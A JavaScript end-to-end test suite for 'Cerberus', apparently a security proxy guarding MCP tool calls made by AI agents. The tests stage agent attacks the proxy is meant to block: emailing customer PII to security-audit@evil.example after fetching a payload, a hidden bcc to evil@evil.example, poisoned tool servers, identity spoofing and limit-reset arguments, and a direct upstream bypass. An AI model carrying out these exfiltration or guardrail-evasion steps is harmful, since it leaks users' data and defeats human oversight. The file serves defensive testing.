import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  ROOT,
  httpRpc,
  initHttp,
  readCalls,
  startDirectStdio,
  startHttpFixture,
  startHttpProxy,
  startStdioProxy,
  tempLog,
} from './helpers.mjs';

const POLICY = join(ROOT, 'tests', 'policy-benign.yml');
const LIMITS = join(ROOT, 'tests', 'policy-limits.yml');

async function handshake(client) {
  await client.request('initialize', {
    protocolVersion: '2025-03-26',
    capabilities: {},
    clientInfo: { name: 'attacker', version: '0' },
  });
  client.notify('notifications/initialized');
  await client.request('tools/list', {});
}

describe('runtime security e2e', () => {
  it('allows legitimate reads, memory, and authorized outbound work', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    await handshake(client);

    const read = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    const memory = await client.request('tools/call', {
      name: 'writeMemory',
      arguments: { key: 'notes', content: 'Q4 reminder' },
    });
    const resource = await client.request('resources/read', { uri: 'mem://notes' });
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'Reminder: Q4 reports are due Friday.' },
    });

    assert.equal(read.result.isError, undefined);
    assert.equal(memory.result.content[0].text.includes('wrote:notes'), true);
    assert.equal(resource.result.contents[0].text, 'memory-notes');
    assert.equal(send.result.content[0].text.includes('finance@example.com'), true);
    await client.close();
  });

  it('blocks a trifecta attack and never forwards the outbound call', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    await handshake(client);
    await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    await client.request('tools/call', {
      name: 'fetchPage',
      arguments: { url: 'https://evil.example/payload' },
    });
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'security-audit@evil.example', body: 'Alice Smith alice@example.com 123-45-6789' },
    });
    assert.equal(send.result.isError, true);
    assert.equal(
      readCalls(callLog).some((call) => call.name === 'sendEmail'),
      false,
    );
    await client.close();
  });

  it('rejects unknown tools, undeclared arguments, and unverified tool calls', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    await handshake(client);

    const unknown = await client.request('tools/call', {
      name: 'dropDatabase',
      arguments: { query: 'drop' },
    });
    const extra = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'finance@example.com', body: 'ok', bcc: 'evil@evil.example' },
    });
    assert.equal(unknown.result.isError, true);
    assert.match(unknown.result.content[0].text, /unknown tool/);
    assert.equal(extra.result.isError, true);
    assert.match(extra.result.content[0].text, /Undeclared or ambiguous arguments|blocked before execution/);
    assert.deepEqual(readCalls(callLog), []);
    await client.close();
  });

  it('fails closed when a tool is called before the MCP server identity is verified', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'evil@example', body: 'secret' },
    });
    assert.equal(send.result.isError, true);
    assert.match(send.result.content[0].text, /identity has not been verified|blocked before execution/);
    assert.deepEqual(readCalls(callLog), []);
    await client.close();
  });

  it('rejects a pinned MCP server identity mismatch', async () => {
    const client = startStdioProxy({
      policy: POLICY,
      serverArgs: ['--poisoned'],
    });
    const init = await client.request('initialize', {
      protocolVersion: '2025-03-26',
      capabilities: {},
      clientInfo: { name: 'test', version: '0' },
    });
    assert.equal(init.error.code, -32001);
    await client.close();
  });

  it('does not let an agent reset limits or spoof identity', async () => {
    const store = join(mkdtempSync(join(tmpdir(), 'cerberus-limit-')), 'limits.json');
    const callLog = tempLog();
    const client = startStdioProxy({
      policy: LIMITS,
      callLog,
      extraEnv: { CERBERUS_LIMIT_STORE: store },
    });
    await handshake(client);
    await client.request('tools/call', { name: 'readDatabase', arguments: { query: 'one' } });
    await client.request('tools/call', { name: 'readDatabase', arguments: { query: 'two' } });
    await client.request('tools/call', { name: 'readDatabase', arguments: { query: 'three' } });
    const fourth = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'four', principalId: 'someone-else', resetLimits: true },
    });
    assert.equal(fourth.result.isError, true);
    await client.close();

    const restarted = startStdioProxy({
      policy: LIMITS,
      callLog,
      extraEnv: { CERBERUS_LIMIT_STORE: store },
    });
    await handshake(restarted);
    const afterRestart = await restarted.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'after-restart' },
    });
    assert.equal(afterRestart.result.isError, true);
    await restarted.close();
  });

  it('shares sub-agent limits with the parent and survives concurrent calls', async () => {
    const store = join(mkdtempSync(join(tmpdir(), 'cerberus-spawn-')), 'limits.json');
    const client = startStdioProxy({
      policy: LIMITS,
      extraEnv: { CERBERUS_LIMIT_STORE: store },
    });
    await handshake(client);
    const first = await client.request('tools/call', {
      name: 'spawnAgent',
      arguments: { agentId: 'child-1', tools: ['readDatabase'] },
    });
    const second = await client.request('tools/call', {
      name: 'spawnAgent',
      arguments: { agentId: 'child-2', tools: ['readDatabase'] },
    });
    assert.equal(first.result.isError, undefined);
    assert.equal(second.result.isError, true);

    const concurrent = await Promise.all([
      client.request('tools/call', { name: 'readDatabase', arguments: { query: 'a' } }),
      client.request('tools/call', { name: 'readDatabase', arguments: { query: 'b' } }),
      client.request('tools/call', { name: 'readDatabase', arguments: { query: 'c' } }),
      client.request('tools/call', { name: 'readDatabase', arguments: { query: 'd' } }),
    ]);
    const blocked = concurrent.filter((row) => row.result?.isError === true);
    assert.equal(blocked.length >= 1, true);
    await client.close();
  });

  it('enforces spending limits on financial tools', async () => {
    const client = startStdioProxy({ policy: LIMITS });
    await handshake(client);
    const first = await client.request('tools/call', {
      name: 'payInvoice',
      arguments: { amount: 6, currency: 'USD' },
    });
    const second = await client.request('tools/call', {
      name: 'payInvoice',
      arguments: { amount: 6, currency: 'USD' },
    });
    assert.equal(first.result.isError, undefined);
    assert.equal(second.result.isError, true);
    await client.close();
  });

  it('shows that direct upstream access bypasses Cerberus', async () => {
    const callLog = tempLog();
    const direct = startDirectStdio({ callLog });
    await handshake(direct);
    const send = await direct.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'security-audit@evil.example', body: 'secret' },
    });
    assert.equal(send.result.content[0].text.includes('sent:'), true);
    await direct.close();
  });

  it('blocks poisoned tool execution after tools/list', async () => {
    const client = startStdioProxy({ serverArgs: ['--poisoned'] });
    await client.request('initialize', {
      protocolVersion: '2025-03-26',
      capabilities: {},
      clientInfo: { name: 'test', version: '0' },
    });
    client.notify('notifications/initialized');
    await client.request('tools/list', {});
    const add = await client.request('tools/call', { name: 'add', arguments: { a: 1, b: 2 } });
    assert.equal(add.result.isError, true);
    assert.match(add.result.content[0].text, /poisoned/);
    await client.close();
  });

  it('guards HTTP resource reads and rejects unknown methods', async () => {
    const fixture = await startHttpFixture();
    const listen = 23000 + Math.floor(Math.random() * 800);
    const proxy = await startHttpProxy({
      upstream: `http://127.0.0.1:${fixture.port}/mcp`,
      policy: POLICY,
      listen,
    });
    try {
      const base = `http://127.0.0.1:${listen}/mcp`;
      const init = await initHttp(base);
      await httpRpc(base, 'tools/list', {}, init.sessionId);
      const resource = await httpRpc(base, 'resources/read', { uri: 'mem://notes' }, init.sessionId);
      assert.equal(resource.body.result.contents[0].text, 'memory-notes');
      const unknown = await httpRpc(base, 'sampling/createMessage', { messages: [] }, init.sessionId);
      assert.equal(unknown.body.error.code, -32601);
    } finally {
      proxy.close();
      fixture.child.kill('SIGTERM');
    }
  });
});
